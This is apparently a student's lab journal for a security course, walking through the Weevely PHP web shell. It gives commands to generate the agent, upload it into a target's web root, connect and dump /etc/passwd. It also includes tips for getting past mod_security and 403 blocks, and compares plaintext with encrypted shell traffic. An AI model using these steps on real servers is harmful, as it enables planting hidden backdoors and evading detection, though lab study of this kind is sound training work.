<html>
<body>
<!--StartFragment--><html><head></head><body><h1>Weevely Web Shell - Tech Journal</h1>
<p><strong>Derek Aquino | SEC-335 - Class Activity 8.1 | December 5, 2024</strong></p>
<hr>
<h2>Overview</h2>
<p>Weevely is a steganographic PHP web shell that obfuscates all communication to evade IDS/IPS detection, unlike traditional web shells that transmit in plaintext.</p>
<hr>
<h2>Weevely Usage Guide</h2>
<h3>1. Generate Agent</h3>
<pre><code class="language-bash">weevely generate &lt;password&gt; &lt;output_file&gt;
</code></pre>
<p><strong>Example:</strong></p>
<pre><code class="language-bash">weevely generate password123 agent_derek.php
</code></pre>
<h3>2. Upload to Target</h3>
<p><strong>Via FTP:</strong></p>
<pre><code class="language-bash">ftp anonymous@&lt;target_ip&gt;
cd upload
put agent_derek.php
</code></pre>
<p><strong>Via SCP:</strong></p>
<pre><code class="language-bash">scp agent_derek.php user@&lt;target_ip&gt;:/tmp/
ssh user@&lt;target_ip&gt;
sudo cp /tmp/agent_derek.php /var/www/html/
sudo chmod 644 /var/www/html/agent_derek.php
</code></pre>
<h3>3. Connect</h3>
<pre><code class="language-bash">weevely http://&lt;target_ip&gt;/agent_derek.php &lt;password&gt;
</code></pre>
<h3>4. Common Commands</h3>
<pre><code class="language-bash">:system.info              # System information
:audit.etcpasswd          # Dump /etc/passwd
:file.read &lt;file&gt;         # Read files
cat /etc/passwd           # Execute commands
ls, pwd, whoami           # Basic shell commands
</code></pre>
<h3>5. Troubleshooting</h3>
<p><strong>"Backdoor communication failed"</strong></p>
<ul>
<li>Verify password matches generation command</li>
<li>Test URL in browser (should show blank/gibberish)</li>
<li>Check file permissions: <code>chmod 644</code></li>
</ul>
<p><strong>"Error 403"</strong></p>
<ul>
<li>Move agent to different directory (/uploads/, /admin/)</li>
<li>Check for mod_security blocking requests</li>
<li>Try different file extension (.php5, .phtml)</li>
</ul>
<hr>
<h2>Traffic Analysis Comparison</h2>
<h3>Traditional Web Shell (Deliverable 1)</h3>
<p><strong>Plaintext Communication:</strong></p>
<pre><code>GET /simple-backdoor.php?cmd=cat%20/etc/passwd HTTP/1.1

root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
[Full /etc/passwd visible in clear text]
</code></pre>
<h3>Weevely Web Shell (Deliverable 3)</h3>
<p><strong>Obfuscated Communication:</strong></p>
<pre><code>POST /agent_derek.php HTTP/1.1
Content-Type: application/x-www-form-urlencoded

NAcKSzLBVe3odwKPweUZftwaDRGGuhYjDSn8ZiQpB1MwCpqd3cHANKdbm
4TP40xFZTYoYN0C3bD1bfeeA7f4SG5sDowv0vhU/t7lGPDkFft8T0/
[Encrypted/encoded data - no visible commands or output]
</code></pre>
<h3>Key Differences</h3>

Aspect | Traditional | Weevely
-- | -- | --
Communication | Plaintext | Encrypted
IDS Detection | Easy | Difficult
Traffic Pattern | Clear commands | Random data
Stealth | Low | High


<hr>
<h2>Assignment Reflections</h2>
<h3>Challenges Encountered</h3>
<p><strong>1. Authentication Issues</strong></p>
<ul>
<li>SCP failed with "Permission denied" when uploading directly to <code>/var/www/html/</code></li>
<li><strong>Solution:</strong> Uploaded to <code>/tmp/</code> first, then used sudo to move to web directory</li>
</ul>
<p><strong>2. Weevely Connection Failures</strong></p>
<ul>
<li>Agent generated but connection returned "Backdoor communication failed"</li>
<li><strong>Solution:</strong> Verified password in bash history with <code>history | grep "weevely generate"</code></li>
</ul>
<p><strong>3. HTTP 403 Errors</strong></p>
<ul>
<li>Connected successfully but commands triggered 403 errors</li>
<li><strong>Likely cause:</strong> mod_security or WAF blocking POST requests</li>
<li><strong>Learning:</strong> Not all successful uploads guarantee functional backdoors</li>
</ul>
<p><strong>4. Finding Uploaded Agent</strong></p>
<ul>
<li>Lost track of agent file location after generation</li>
<li><strong>Solution:</strong> Used <code>find ~/ -name "agent_derek*"</code> to locate all instances</li>
</ul>
<h3>Key Takeaways</h3>
<ol>
<li>
<p><strong>Obfuscation = Stealth</strong>: Weevely's encrypted traffic is nearly impossible to analyze without the password, while traditional shells expose everything in plaintext.</p>
</li>
<li>
<p><strong>Defense Perspective</strong>: This exercise highlighted how difficult it is to detect sophisticated web shells. Organizations need behavior-based detection, not just signature matching.</p>
</li>
<li>
<p><strong>Operational Security</strong>: Uploading files requires understanding target permissions and web server configuration. Multiple upload methods should be tested.</p>
</li>
<li>
<p><strong>Documentation Importance</strong>: Keeping track of passwords and file locations is critical. Used <code>history</code> command extensively to recover lost information.</p>
</li>
<li>
<p><strong>Real-World Application</strong>: Understanding both traditional and obfuscated web shells is essential for penetration testing and incident response.</p>
</li>
</ol>
<h3>What Worked Well</h3>
<ul>
<li>FTP upload method was straightforward for pippin</li>
<li>Using <code>/tmp/</code> as staging directory bypassed permission issues</li>
<li>Wireshark effectively captured obfuscated traffic for analysis</li>
</ul>
<h3>What Could Be Improved</h3>
<ul>
<li>Better initial reconnaissance of target permissions</li>
<li>Testing agent accessibility in browser before attempting Weevely connection</li>
<li>Documenting passwords and file paths in real-time rather than relying on bash history</li>
</ul>
<hr>
<h2>Conclusion</h2>
<p>Weevely demonstrates the evolution of post-exploitation tools toward stealth and evasion. While traditional web shells remain effective for quick access, obfuscated shells like Weevely are necessary for maintaining persistent access in monitored environments. This assignment reinforced the importance of understanding both offensive techniques and their defensive countermeasures in cybersecurity.</p></body></html><!--EndFragment-->
</body>
</html>